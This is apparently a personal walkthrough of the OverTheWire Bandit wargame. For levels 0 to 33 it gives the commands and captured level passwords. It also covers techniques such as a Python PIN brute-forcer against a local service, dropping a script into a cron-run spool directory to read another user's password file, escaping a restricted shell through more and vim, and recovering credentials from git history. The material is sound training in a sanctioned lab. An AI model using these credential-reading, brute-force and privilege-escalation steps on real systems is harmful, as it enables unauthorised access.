# Bandit (OverTheWire) writeup

> https://overthewire.org/wargames/bandit/bandit0.html

## 0
It's given that the password is in `readme`. We have sufficient privileges, 
```bash
>>> bandit0@bandit:~$ cat readme
Congratulations on your first steps into the bandit game!!
Please make sure you have read the rules at https://overthewire.org/rules/
If you are following a course, workshop, walkthrough or other educational activity,
please inform the instructor about the rules as well and encourage them to
contribute to the OverTheWire community so we can keep these games free!

The password you are looking for is: 6y2kwnwK6grgvwvpvLaa2T1cpFEKOhNR
```


## 1
The password is in a file called `-`, so
```bash
bandit1@bandit:~$ cat ./-
PK8fYLZg2hnHSz83plBL1iEPKdD3QToB
```

## 2
To pass a name with spaces we use
```bash
bandit2@bandit:~$ cat -- '--spaces in this filename--'
7ZZ2LFrykP2zEyvBl4m3clcL7tGYJPME
```

## 3

First, we use `cd inhere` then to list hidden files:
```bash
bandit3@bandit:~$ cd inhere
bandit3@bandit:~/inhere$ ls -la
total 12
drwxr-xr-x 2 root    root    4096 Sep 26 21:53 .
drwxr-xr-x 3 root    root    4096 Sep 26 21:53 ..
-rw-r----- 1 bandit4 bandit3   33 Sep 26 21:53 ...Hiding-From-You
bandit3@bandit:~/inhere$ cat ./...Hiding-From-You
xzTXq1rDJQVVAzdv5cHq1TQytTWufAMq
```

## 4

Again, `cd inhere` then:
```bash
bandit4@bandit:~/inhere$ ls
-file00  -file01  -file02  -file03  -file04  -file05  -file06  -file07  -file08  -file09
```
It's only 10 files. No problem!
```bash
bandit4@bandit:~/inhere$ cat ./-file00
* Nonsense *
bandit4@bandit:~/inhere$ cat ./-file01
* Nonsense *
bandit4@bandit:~/inhere$ cat ./-file02
* Nonsense *
bandit4@bandit:~/inhere$ cat ./-file03
* Nonsense *
bandit4@bandit:~/inhere$ cat ./-file04
* Nonsense *
bandit4@bandit:~/inhere$ cat ./-file05
* Nonsense *
bandit4@bandit:~/inhere$ cat ./-file06
* Nonsense *
bandit4@bandit:~/inhere$ cat ./-file07
6C7h9GD8M6ai5nr7wo1RonrzFjj9yIrG
```

## 5

And once again, `cd inhere` then we use the `find` command:
```bash
bandit5@bandit:~/inhere$ find . -type f -size 1033c -not -executable -exec file {} + | grep ASCII
./maybehere07/.file2: ASCII text, with very long lines (1000)
bandit5@bandit:~/inhere$ cat ./maybehere07/.file2
pXa26xhMWaC2SvDotA4r9EgZkulOeSBW
                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                        bandit5@bandit:~/inhere$
```

## 6

Now, we don't know the exact directory of the password, so we will use `find` on `/`.
```bash
bandit6@bandit:~$ find / -type f -user bandit7 -group bandit6 -size 33c | grep bandit7
find: ‘/root’: Permission denied
find: ‘/boot/efi’: Permission denied
.
.
.
find: ‘/var/lib/private’: Permission denied
find: ‘/var/lib/snapd/cookie’: Permission denied
find: ‘/var/lib/snapd/void’: Permission denied
find: ‘/var/lib/chrony’: Permission denied
/var/lib/dpkg/info/bandit7.password
bandit6@bandit:~$ cat /var/lib/dpkg/info/bandit7.password
Bmnnvf82KzQlfxgAI2d1zYbr1u9pr3E3
```

## 7

Easy. It's in `data.txt` next to the word "millionth", so we will use `cat`+`grep`:
```bash
bandit7@bandit:~$ cat data.txt | grep millionth
millionth       VR1ljMayciFxbnUokuQmJFw6QC9VKtub
```

## 8

I am too lazy to use only linux commands, so we will put `data.txt` into a python program:


```py
data = '''
...
...
'''

dct = {}

for line in data.splitlines():
    if line not in dct:
        dct[line] = 0
    dct[line] += 1

for line in dct:
    if dct[line] == 1:
        print(line)

>>> EjmOSvuAu7sGAHqHVcBDPirRe9T03kxl
```

## 9

The password is in one of the few human-readable lines, so `strings` should work. Also, we know its near some `=`, (I assume at least 2) so:
```bash
bandit9@bandit:~$ strings data.txt | grep ==
}7;========== the
========== password
========== is
========== B0s2khmbT9u0geKuOoVGW3JZKhndE3BG
```

## 10

Easy.
```bash
bandit10@bandit:~$ cat data.txt
VGhlIHBhc3N3b3JkIGlzIHBZZk9ZNkh3VXNEajVyTDlVdnloVTdNQ212OHZONVJvCg==
bandit10@bandit:~$ echo VGhlIHBhc3N3b3JkIGlzIHBZZk9ZNkh3VXNEajVyTDlVdnloVTdNQ212OHZONVJvCg== | base64 -d
The password is pYfOY6HwUsDj5rL9UvyhU7MCmv8vN5Ro
```

## 11

Getting the ciphertext:
```bash
bandit11@bandit:~$ cat data.txt
Gur cnffjbeq vf TEBbmJCB8DlA0zTewHxVQ0JPLxMvDkeA
```

```py
s = 'Gur cnffjbeq vf TEBbmJCB8DlA0zTewHxVQ0JPLxMvDkeA'
d = {}
for c in (65, 97):
    for i in range(26):
        d[chr(i+c)] = chr((i+13) % 26 + c)

print("".join([d.get(c, c) for c in s]))
>>> he password is GROozWPO8QyN0mGrjUkID0WCYkZiQxrN
```

## 12

The file was encoded if those layer in this (reverse) order:

1. Hexdump
2. gzip
3. bzip2
4. gzip
5. tar
6. tar
7. bzip2
8. tar
9. gzip
10. ASCII (The password is `qQYQiHOBPR8zR61qxYqX45quvihF2uzk`)

## 13

I get a file named `sshkey.private`, which I copy to my machine, then run `ssh -i .\sshkey.private bandit14@bandit.labs.overthewire.org -p 2220`

and then
```bash
bandit14@bandit:~$ cat  /etc/bandit_pass/bandit14
aaWecNkG4FhxJQxz07uiwzVP6bJiYS65
```

## 14

Using `nc`:
```bash
bandit14@bandit:~$ nc 127.0.0.1 30000
aaWecNkG4FhxJQxz07uiwzVP6bJiYS65
Correct!
pbLYuZtTg4MgaqfJx8jbA9gKKGqM68A7
```

## 15

```bash
bandit15@bandit:~$ openssl s_client 127.0.0.1:30001
pbLYuZtTg4MgaqfJx8jbA9gKKGqM68A7
Correct!
kS0Hf0u5HiXFwKMKFqXvPdOTNGGa0X8V
```

## 16

Using `nmap` to scan the ports,
```bash
bandit16@bandit:~$ nmap -sV 127.0.0.1 -p31000-32000
Starting Nmap 7.98 ( https://nmap.org ) at 2026-10-25 17:32 +0000
Nmap scan report for localhost (127.0.0.1)
Host is up (0.00011s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT      STATE SERVICE     VERSION
31046/tcp open  echo
31518/tcp open  ssl/echo
31691/tcp open  echo
31790/tcp open  ssl/unknown
31960/tcp open  echo
```

Using again `openssl` to connect to the non-echo service, we get an openssl key again, then connecting with it to the next level we have:
```bash
bandit17@bandit:~$ cat /etc/bandit_pass/bandit17
pWXMAZoxGC8JmDMfmT5MGEsobMM3vnj2
```

## 17

Pasting into a python program:
```py
new = '''H5xIzM6PQAYyoMOkhrwF9QvHVdmLxjUM
.
.
.
SIBfOkAFeR4QZQVqk5bMOH0frg0rKsdF'''

old = '''H5xIzM6PQAYyoMOkhrwF9QvHVdmLxjUM
.
.
.
SIBfOkAFeR4QZQVqk5bMOH0frg0rKsdF'''


for line in new.splitlines():
    if line not in old:
        print(line)
>>> OQxXZjELndr90zuhOTDYBEomI0SZITXI
```

## 18

I cannot log into the ssh shell. Fortunatly, i can still run single commands:
```bash
PS C:\Users\Erri4\Downloads> ssh bandit18@bandit.labs.overthewire.org -p 2220 "cat readme"
                         _                     _ _ _
                        | |__   __ _ _ __   __| (_) |_
                        | '_ \ / _` | '_ \ / _` | | __|
                        | |_) | (_| | | | | (_| | | |_
                        |_.__/ \__,_|_| |_|\__,_|_|\__|


                      This is an OverTheWire game server.
            More information on http://www.overthewire.org/wargames

backend: gibson-1
bandit18@bandit.labs.overthewire.org's password:
KpsOfPkcP7i1FlIExk2QEjyt6dw8dxZI
```

## 19

```bash
bandit19@bandit:~$ ./bandit20-do cat /etc/bandit_pass/bandit20
4pIjcunZ0fK2vmp3IwfG8Vf7VhxD6pOA
```

## 20

We have a file that connects to given port, and then if recieved the password for the current level it will reply with the next password. We will use `np` with the `lp` flag:

```bash
bandit20@bandit:~$ echo "4pIjcunZ0fK2vmp3IwfG8Vf7VhxD6pOA" | netcat -lp 5000
```

And on another `ssh`: 
```bash
bandit20@bandit:~$ ./suconnect 5000
Read: 4pIjcunZ0fK2vmp3IwfG8Vf7VhxD6pOA
Password matches, sending next password
```

Looking at the first one we see
```bash
bandit20@bandit:~$ echo "4pIjcunZ0fK2vmp3IwfG8Vf7VhxD6pOA" | netcat -lp 5000
bW9kBv5WC3P4yoDyf12LSdGuNz5ka6hY
```

## 21

```bash
bandit21@bandit:~$ cd /etc/cron.d/
bandit21@bandit:/etc/cron.d$ ls
behemoth4_cleanup  cronjob_bandit22  cronjob_bandit24  leviathan5_cleanup    otw-tmp-dir
clean_tmp          cronjob_bandit23  e2scrub_all       manpage3_resetpw_job
bandit21@bandit:/etc/cron.d$ cat cronjob_bandit2
cat: cronjob_bandit2: No such file or directory
bandit21@bandit:/etc/cron.d$ cat cronjob_bandit22
@reboot bandit22 /usr/bin/cronjob_bandit22.sh &> /dev/null
* * * * * bandit22 /usr/bin/cronjob_bandit22.sh &> /dev/null
bandit21@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit22.sh
#!/bin/bash
chmod 644 /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
cat /etc/bandit_pass/bandit22 > /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
```
We see it's printing the password to `/tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv`:
```bash
bandit21@bandit:/etc/cron.d$ cat /tmp/t7O6lds9S0RqQh9aMcz6ShpAoZKF7fgv
RYVux2rHEm9tiXHmLFzuR7Vhx6AZQMEz
```

## 22

```bash
bandit22@bandit:~$ cd /etc/cron.d/
bandit22@bandit:/etc/cron.d$ ls
behemoth4_cleanup  cronjob_bandit22  cronjob_bandit24  leviathan5_cleanup    otw-tmp-dir
clean_tmp          cronjob_bandit23  e2scrub_all       manpage3_resetpw_job
bandit22@bandit:/etc/cron.d$ cat cronjob_bandit23
@reboot bandit23 /usr/bin/cronjob_bandit23.sh  &> /dev/null
* * * * * bandit23 /usr/bin/cronjob_bandit23.sh  &> /dev/null
bandit22@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit23.sh
#!/bin/bash

myname=$(whoami)
mytarget=$(echo I am user $myname | md5sum | cut -d ' ' -f 1)

echo "Copying passwordfile /etc/bandit_pass/$myname to /tmp/$mytarget"

cat /etc/bandit_pass/$myname > /tmp/$mytarget
bandit22@bandit:/etc/cron.d$ myname="bandit23"
bandit22@bandit:/etc/cron.d$ mytarget=$(echo I am user $myname | md5sum | cut -d ' ' -f 1)
bandit22@bandit:/etc/cron.d$ cat /tmp/$mytarget
gKXDTAXnIz3OBxiPjRZ2uqutUlPZrBsw
```

## 23


```bash
bandit23@bandit:~$ cd /etc/cron.d
bandit23@bandit:/etc/cron.d$ ls
behemoth4_cleanup  cronjob_bandit22  cronjob_bandit24  leviathan5_cleanup    otw-tmp-dir
clean_tmp          cronjob_bandit23  e2scrub_all       manpage3_resetpw_job
bandit23@bandit:/etc/cron.d$ cat cronjob_bandit24
@reboot bandit24 /usr/bin/cronjob_bandit24.sh &> /dev/null
* * * * * bandit24 /usr/bin/cronjob_bandit24.sh &> /dev/null
bandit23@bandit:/etc/cron.d$ cat /usr/bin/cronjob_bandit24.sh
#!/bin/bash

shopt -s nullglob

myname=$(whoami)

cd /var/spool/"$myname"/foo || exit
echo "Executing and deleting all scripts in /var/spool/$myname/foo:"
for i in * .*;
do
    if [ "$i" != "." ] && [ "$i" != ".." ];
    then
        echo "Handling $i"
        owner="$(stat --format "%U" "./$i")"
        if [ "${owner}" = "bandit23" ] && [ -f "$i" ]; then
            timeout -s 9 60 "./$i"
        fi
        rm -rf "./$i"
    fi
done
```
We see it's deleting all files in `/var/spool/bandit24/foo` and if the owner is `bandit23` it runs them before deletion, so we need to create a file that gives us the flag, then copy it to `/var/spool/bandit24/foo/`.

```bash
bandit23@bandit:~$ mktemp -d
/tmp/tmp.489E8GEcCq
bandit23@bandit:~$ chmod 777 /tmp/tmp.489E8GEcCq
bandit23@bandit:~$ cd /tmp/tmp.489E8GEcCq
bandit23@bandit:/tmp/tmp.489E8GEcCq$ nano script.sh
bandit23@bandit:/tmp/tmp.489E8GEcCq$ chmod 777 script.sh
bandit23@bandit:/tmp/tmp.489E8GEcCq$ cp script.sh /var/spool/bandit24/foo/script.sh
```

Where `script.sh` contains
```bash
#!/bin/bash
cat /etc/bandit_pass/bandit24 > /tmp/tmp.489E8GEcCq/psswd
```

After a while:
```bash
bandit23@bandit:/tmp/tmp.489E8GEcCq$ ls
script.sh
bandit23@bandit:/tmp/tmp.489E8GEcCq$ ls
psswd  script.sh
bandit23@bandit:/tmp/tmp.489E8GEcCq$ cat psswd
hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv
```

## 24


```bash
bandit24@bandit:~$ mktemp -d
/tmp/tmp.7sJntAqF37
bandit24@bandit:~$ cd /tmp/tmp.7sJntAqF37
bandit24@bandit:/tmp/tmp.7sJntAqF37$ touch file.py
bandit24@bandit:/tmp/tmp.7sJntAqF37$ nano file.py
bandit24@bandit:/tmp/tmp.7sJntAqF37$ python3 file.py
I am the pincode checker for user bandit25. Please enter the password for user bandit24 and the secret pincode on a single line, separated by a space.

Correct!
The password of user bandit25 is SoHfqMOEqIX2IYKVciZxvgpR9a2Djx4P
bandit24@bandit:/tmp/tmp.7sJntAqF37$ cat file.py
```
```py
import socket

s = socket.socket()
s.connect(('127.0.0.1', 30002))

pss = b'hVQMk3lJNsmQ7VF3ubyrNNBom7BOgVXv '
print(s.recv(1024).decode())
for code in range(10000):
    s.send(pss + (str(code) + '0' * (4 - len(str(code)))).encode() + b"\n")
    r = s.recv(1024).decode()
    if 'Wrong' not in r:
        print(r)
        break
```

## 25

We are given another ssh key, connecting with it just kicks us. The shells are stored in `/etc/passwd` so in bandit25 we run:
```bash
bandit25@bandit:~$ cat /etc/passwd | grep bandit26
bandit26:x:11026:11026:bandit level 26:/home/bandit26:/usr/bin/showtext
bandit25@bandit:~$ cat /usr/bin/showtext
#!/bin/sh

export TERM=linux

exec more ~/text.txt
exit 0
```
We see that the shell was changed to `more`. We know that if `more` cannot output the whole text it goes into "interactive mode". Resizing the window, it indeed worked, and then pressing `v` indeed opened `vim`. We know `vim` has a command called `:shell` to open the shell, but it won't work because the shell is `/usr/bin/showtext`. But, we can use `:set shell=/bin/bash` then `:shell` to open the shell:
```bash
:shell
bandit26@bandit:~$ cat /etc/bandit_pass/bandit26
jHdv2ELQhT22BkprMNDjybZDAkw1zeBJ
```

## 26

Using the same method from level 25 (but this time with a password):
```bash
:shell
bandit26@bandit:~$ ls
bandit27-do  text.txt
bandit26@bandit:~$ ./bandit27-do
Run a command as another user.
  Example: ./bandit27-do id
bandit26@bandit:~$ ./bandit27-do cat /etc/bandit_pass/bandit27
STJLJBRRphMxKB392CT4iOr5CbzPU9ER
```

## 27

After cloning, we find a `README.md` file containing
```md
The password to the next level is: y8Yd2ssKcpHpud7UvOSOxwamRMzIGIeQ
```

## 28

After cloning, we again find a `README.md` file containing
```md
# Bandit Notes
Some notes for level29 of bandit.

## credentials

- username: bandit29
- password: xxxxxxxxxx
```

This time, it's not leaked. But looking at the comment history, we see a comment labeled "fix info leak". Looking at the changes we see the password was `Em7eGtqaMySwNFjCpwzzHhLhospOcdt0`

## 29

After cloning, we see nothing suspicious in the file/commit history, but we have another trick: branches.
```ps
PS C:\Users\Erri4\Downloads\repo> git branch -la
* master
  remotes/origin/HEAD -> origin/master
  remotes/origin/dev
  remotes/origin/master
  remotes/origin/sploits-dev
PS C:\Users\Erri4\Downloads\repo> git checkout dev
branch 'dev' set up to track 'origin/dev'.
Switched to a new branch 'dev'
PS C:\Users\Erri4\Downloads\repo> more .\README.md
```
```md
# Bandit Notes                                                                                                          
Some notes for bandit30 of bandit.

## credentials

- username: bandit30
- password: jq9Dfg2rXsfYsWMgFuKlXhphjdH7USgX
```

## 30

After cloning, we see nothing in the file/commit history/branches. There is only one thing left to check: tags.

```ps
PS C:\Users\Erri4\Downloads\repo> git tag
secret
PS C:\Users\Erri4\Downloads\repo> git show secret
82NkymblpGBYmIXG6ZQ8YldBYstHpfUf
```

## 31

Following the instructions in `README.md`:
```bash
erri4@Erri4:/mnt/c/users/erri4/downloads/repo$ touch key.txt
erri4@Erri4:/mnt/c/users/erri4/downloads/repo$ echo May I come in?
May I come in?
erri4@Erri4:/mnt/c/users/erri4/downloads/repo$ echo May I come in? > key.txt
erri4@Erri4:/mnt/c/users/erri4/downloads/repo$ git add -f key.txt
# not adding all because of .gitignore
erri4@Erri4:/mnt/c/users/erri4/downloads/repo$ git commit -m "."
[master 8c81d01] .
 1 file changed, 1 insertion(+)
 create mode 100644 key.txt
erri4@Erri4:/mnt/c/users/erri4/downloads/repo$ git push
                         _                     _ _ _
                        | |__   __ _ _ __   __| (_) |_
                        | '_ \ / _` | '_ \ / _` | | __|
                        | |_) | (_| | | | | (_| | | |_
                        |_.__/ \__,_|_| |_|\__,_|_|\__|


                      This is an OverTheWire game server.
            More information on http://www.overthewire.org/wargames

backend: gibson-1
bandit31-git@bandit.labs.overthewire.org's password:
Enumerating objects: 4, done.
Counting objects: 100% (4/4), done.
Delta compression using up to 8 threads
Compressing objects: 100% (2/2), done.
Writing objects: 100% (3/3), 316 bytes | 21.00 KiB/s, done.
Total 3 (delta 0), reused 0 (delta 0), pack-reused 0 (from 0)
remote: ### Attempting to validate files... ####
remote:
remote: .oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.
remote:
remote: Well done! Here is the password for the next level:
remote: pWuj5jBQ6IgV0NXwiH6g1pXRF8S1YvbT
remote:
remote: .oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.oOo.
remote:
To ssh://bandit.labs.overthewire.org:2220/home/bandit31-git/repo
 ! [remote rejected] master -> master (pre-receive hook declined)
error: failed to push some refs to 'ssh://bandit.labs.overthewire.org:2220/home/bandit31-git/repo'
```

## 32

After some trying, I realized it's turning everything to uppercase so no command is found. Then I thought of `$0` which contains the shell's name, so I can just run:
```bash
WELCOME TO THE UPPERCASE SHELL
>> $0
ls
uppershell
cat /etc/bandit_pass/bandit33
u4P2CyPOwPGLe94RdD9Uo2FxFwvnFswM
```

## 33

```bash
bandit33@bandit:~$ ls
README.txt
bandit33@bandit:~$ cat README.txt
Congratulations on solving the last level of this game!

At this moment, there are no more levels to play in this game. However, we are constantly working
on new levels and will most likely expand this game with more levels soon.
Keep an eye out for an announcement on our usual communication channels!
In the meantime, you could play some of our other wargames.

If you have an idea for an awesome new level, please let us know!
```